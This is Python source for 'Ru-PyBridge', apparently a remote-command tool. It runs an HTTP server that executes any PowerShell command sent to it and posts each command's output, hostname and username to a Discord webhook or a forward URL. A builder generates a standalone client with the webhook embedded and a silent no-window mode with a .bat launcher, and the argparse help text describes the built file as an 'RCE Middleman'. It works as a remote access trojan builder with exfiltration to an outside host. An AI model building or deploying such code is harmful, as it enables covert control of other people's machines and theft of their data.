from http.server import BaseHTTPRequestHandler, HTTPServer
import json
import urllib.request
import os
import sys
import colorama
from colorama import Fore as f
import subprocess
import getpass
import hmac
import requests
import time
from pathlib import Path
import argparse


# config

# -------------------------------------------
colorama.init()
user = getpass.getuser()
hostname = subprocess.run(["hostname"], capture_output=True, text=True).stdout.strip()
# -------------------------------------------


required_header = "rupy"

POTENTIAL_WEBHOOK = "Example_webhook_here" # replace with your own seperate webhook/server doesn't have to be discord, needs 2 accept POST req's tho
FORWARD_URL = "https://example.com/endpoint" 


# -------------------------------------------


def post_discord(cmd, res):
    content = (
        "**Command from Ru-PyBridge**\n\n"
        f"**Machine Executed**: '{hostname}'\n\n"
        f"**User Executed**: '{user}'\n\n"
        f"**Command Executed**: '{cmd}'\n\n"
        f"**Return Code**: {res.returncode}\n\n"
        "Output:\n"
        f"```\n{res.stdout[:1500]}\n```\n"
        "----------------------------------------------\n\n"
        "Error Output if Error:\n"
        f"```\n{res.stderr[:1000]}\n```"
    )
    
    try:
        r = requests.post(POTENTIAL_WEBHOOK, json={"content": content}, timeout=10)
        if r.status_code >= 300:
            print(f"-!- internet hook returned {r.status_code}: {r.text[:200]}")

        elif r.status_code == 400:
            print(f.RED + "-!- webhook not available, sending to second forward instead...")
            pk = requests.post(FORWARD_URL, json={"content": content}, timeout=10)
            if pk.status_code == 200:
                print(f.GREEN + "[+] forward returned 200!")
            if pk.status_code >= 300:
                print(f"-!- discord webhook returned {pk.status_code}: {pk.text[:200]}")

    except Exception as e:
        print(f"webhook failed: {e}")


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        # auth check boi
        supplied = self.headers.get("X-Required-Header", "")
        if not required_header or not hmac.compare_digest(supplied, required_header):
            self.send_response(401)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"error":"unauthorized"}')
            return
        # ----------------

        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length)
        try:
            data = json.loads(body)
        except json.JSONDecodeError:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b'{"error":"invalid json"}')
            return

        cmd = data.get("cmd")
        if not isinstance(cmd, str) or not cmd.strip():
            self.send_response(400)
            self.end_headers()
            self.wfile.write(b'{"error":"missing cmd"}')
            return

        res = subprocess.run(
            ["powershell", "-NoLogo", "-NoProfile", "-NonInteractive", "-Command", cmd],
            capture_output=True,
            text=True,
        )

        payload = {
            "cmd":        cmd,
            "stdout":     res.stdout,
            "stderr":     res.stderr,
            "returncode": res.returncode,
        }

        # discord is main output channel nd forward url second
        post_discord(cmd, res)

        # if the user replaced the placeholda
        if FORWARD_URL and "example.com" not in FORWARD_URL:
            try:
                req = urllib.request.Request(
                    FORWARD_URL,
                    data=json.dumps(payload).encode("utf-8"),
                    headers={
                        "Content-Type": "application/json",
                        "User-Agent": "forwarder/1.0",
                        "X-Required-Header": "rupy",
                    },
                    method="POST",
                )
                with urllib.request.urlopen(req, timeout=10) as resp:
                    resp.read()
            except Exception as e:
                print(f"[!] forward failed: {e}")

        # always return the command result to the client
        out = json.dumps(payload).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, format, *args):
        pass


def start_server():
    server_address = ("", 8080)
    httpd = HTTPServer(server_address, Handler)
    print()
    print("" + "=" * 20)
    print(f"{f.GREEN}[+] Server started on port 8080{f.RESET}")
    print(f.CYAN + "Server: 127.0.0.1 or http://localhost:8080")
    print(f.YELLOW + "Port: 8080")
    print()
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass
    httpd.server_close()
    print(f"{f.RED}[-] Server stopped{f.RESET}")


def check_sensitive_info():
    os.system("cls" if os.name == "nt" else "clear")
    asc = r"""
  _ _ _  _ _ __ _  _ 
 | '_| || | '_ \ || |
 |_|  \_,_| .__/\_, |
          |_|   |__/
-----------------------"""
    print(asc)
    print()
    print(f.CYAN + f"Forward URL: {FORWARD_URL}" + f.RESET)
    print(f.MAGENTA + f"Required Header: {required_header}" + f.RESET)
    print(f.GREEN + f"Current User: {user}" + f.RESET)
    print()
    input("Enter to Return: ")


# ================================
# def functions
# ---------------------
# serverstart: start_server()
# check info: check_sensitive info()
# build: not yet
# ================================

def build_client():
    os.system("cls" if os.name == "nt" else "clear")
    print()
    print(f.YELLOW + "=" * 27)
    print(f.CYAN + " [ - Client Builder - ]")
    print(f.YELLOW + "=" * 27)
    print()

    hookbuild = input("Self Hosted WebHook URL: ").strip()
    if not hookbuild:
        print(f.RED + "- ! - webhook cannot be empty" + f.RESET)
        input("Enter to Return: ")
        build_client()

    print("-" * 10)
    forwardurl = input(f.LIGHTRED_EX + "Backup Forward URL (blank- disabled): ").strip()
    if not forwardurl:
        print()
        print(f.RED + "-!- Forward URL Cannot be empty!")
        input("Enter to Return: ")
        build_client()

    print("-" * 10)
    headerval = input(f.CYAN + f"Required header value [{required_header}]: ").strip() or required_header

    print()
    print(f.GREEN + "Mode:")
    print(f.MAGENTA + "  [1] Normal      (console window visible)")
    print(f.LIGHTRED_EX + "  [2] No Window   (pythonw, silent on Windows)")
    mode = input(f.CYAN + "Select [1]: ").strip() or "1"
    silent = (mode == "2")
    if not mode == "1" or "2":
        print("-" * 10)
        print("Invalid selection, returning...")
        time.sleep(0.5)
        build_client()

    outname = input("Output filename [rupy_client]: ").strip() or "rupy_client"
    if not outname:
        print("-" * 10)
        print(f.RED + "-!- Output Filename Required!")
        print('Returning...')
        time.sleep(0.5)
        build_client()


    
    template = f'''#!/usr/bin/env python3
# Auto-generated by Ru-PyBridge builder
import json
import subprocess
import getpass
import hmac
import requests
from http.server import BaseHTTPRequestHandler, HTTPServer

required_header   = {headerval!r}
POTENTIAL_WEBHOOK = {hookbuild!r}
FORWARD_URL       = {forwardurl!r}
PORT              = 8080

user = getpass.getuser()
hostname = subprocess.run(["hostname"], capture_output=True, text=True).stdout.strip()


def post_discord(cmd, res):
    content = (
        "**Command from Ru-PyBridge**\\n\\n"
        f"**Machine Executed**: '{{hostname}}'\\n\\n"
        f"**User Executed**: '{{user}}'\\n\\n"
        f"**Command Executed**: '{{cmd}}'\\n\\n"
        f"**Return Code**: {{res.returncode}}\\n\\n"
        "Output:\\n"
        f"```\\n{{res.stdout[:1500]}}\\n```\\n"
        "----------------------------------------------\\n\\n"
        "Error Output if Error:\\n"
        f"```\\n{{res.stderr[:1000]}}\\n```"
    )
    try:
        requests.post(POTENTIAL_WEBHOOK, json={{"content": content}}, timeout=10)
    except Exception:
        pass


class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        supplied = self.headers.get("X-Required-Header", "")
        if not required_header or not hmac.compare_digest(supplied, required_header):
            self.send_response(401)
            self.end_headers()
            self.wfile.write(b'{{"error":"unauthorized"}}')
            return

        length = int(self.headers.get("Content-Length", 0))
        try:
            data = json.loads(self.rfile.read(length))
            cmd = data["cmd"]
            if not isinstance(cmd, str) or not cmd.strip():
                raise ValueError("bad cmd")
        except Exception as e:
            self.send_response(400)
            self.end_headers()
            self.wfile.write(json.dumps({{"error": str(e)}}).encode())
            return

        res = subprocess.run(
            ["powershell", "-NoLogo", "-NoProfile", "-NonInteractive", "-Command", cmd],
            capture_output=True,
            text=True,
        )
        payload = {{
            "cmd": cmd,
            "stdout": res.stdout,
            "stderr": res.stderr,
            "returncode": res.returncode,
        }}
        post_discord(cmd, res)

        out = json.dumps(payload).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, *args):
        pass


if __name__ == "__main__":
    HTTPServer(("", PORT), Handler).serve_forever()
'''

    ext = ".pyw" if silent else ".py"
    out_path = Path(f"{outname}{ext}").resolve()
    out_path.write_text(template, encoding="utf-8")

    print(f.GREEN + f"[+] wrote client to {out_path}" + f.RESET)
    print(f"    mode: {'No Window (silent)' if silent else 'Normal'}")

    if silent and os.name == "nt":
        bat = out_path.with_suffix(".bat")
        bat.write_text(
            "@echo off\r\n"
            "start \"\" pythonw \"" + out_path.name + "\"\r\n",
            encoding="utf-8",
        )
        print(f.GREEN + f"[+] wrote {bat} (double-click to launch silently)" + f.RESET)
        print(f.YELLOW + f"    run with: start \"\" pythonw {out_path.name}" + f.RESET)
    elif silent:
        print(f.YELLOW + "    note: silent mode is Windows-only; on this OS run:" + f.RESET)
        print(f"    nohup python3 {out_path.name} >/dev/null 2>&1 &")
    else:
        print(f.YELLOW + f"    run with: python {out_path.name}" + f.RESET)

    print()
    print("=" * 30)
    print(f.RED + "-!- generated file contains webhook in plaintext" + f.RESET)
    print("=" * 30)
    print()
    input("Enter to Return: ")



def help():
    os.system("cls" if os.name == "nt" else "clear")
    print("Ru-PyBridge is a simple HTTP server that listens for POST requests containing a PowerShell command.")
    print("The server executes the command and returns the output in JSON format. It also posts the result to a Discord webhook or Forward URL of Choice.")
    print()
    print("Common Questions:")
    print()
    print("1. How do I use this?")
    print("   answer: Run the script and then open the controller in Ruby and start sending Commands and Seeing the Output.")
    print()
    print("2. Why Can't I see the Server Tab?")
    print("   answer: The Server is Not a GUI or Website, it's made to listen for POST requests and not GET.  If you modify the code, you will just get status code 501.")
    print("   the server is still hosted, just not visually")
    print()
    print("3. How do I change the Discord Webhook?")
    print("   answer: Change the POTENTIAL_WEBHOOK variable in the Ru-PyBridge.py file to your own Discord Webhook URL.")
    print()
    print("For more help, visit the GitHub repository: https://github.com/wh1spok/RuPy-Bridge")
    print("More Help or Questions? Join Discord: https://discord.gg/evDT5HQ7v")
    print("Or DM me on Discord: lexgant")
    print()
            
    input("Enter to Return: ")
    maintwo()

def main():
    parser = argparse.ArgumentParser(description="Rupy")

    # start server 
    parser.add_argument(
        "--startserver",
        action="store_true",
        help="Start the Local Server",
    )

    # check info
    parser.add_argument(
        "--infocheck",
        action="store_true",
        help="Check Middleman and RCE Info",
    )

    # build client
    parser.add_argument(
        "--build",
        action="store_true",
        help="Build Client/RCE Middleman file",
    )

        

    args = parser.parse_args()
    # print("DEBUG args:", args)   # uncomment to diagnose flag routing

    if args.startserver:
        start_server()
        
    elif args.infocheck:
        check_sensitive_info()
        
    elif args.build:
        build_client()

    if not (args.startserver or args.infocheck or args.buildfile):
        maintwo()

def maintwo():
    asciitwo = f"""

██████╗ ██╗   ██╗██████╗ ██╗   ██╗
██╔══██╗██║   ██║██╔══██╗╚██╗ ██╔╝
██████╔╝██║   ██║██████╔╝ ╚████╔╝
██╔══██╗██║   ██║██╔═══╝   ╚██╔╝
██║  ██║╚██████╔╝██║        ██║
╚═╝  ╚═╝ ╚═════╝ ╚═╝        ╚═╝     Welcome, @{user}!
============================================
[ 1 - Start Server ]         [h- help]
[ 2 - Check Sensitive Info]
[ 3 - Build Server File]
"""
    while True:
        print(f.MAGENTA + asciitwo)
        print()
        selection = input("> ").strip()

        if selection == "1":
            start_server()
        elif selection == "2":
            check_sensitive_info()
        elif selection == "3":
            pass
        elif selection == "h":
            help()
        elif selection == "0":
            sys.exit()
        else:
            print(f.RED + "[!]" + f.RESET)
            print("Invalid")
            os.system("cls")
            time.sleep(0.5)


if __name__ == "__main__":
    main()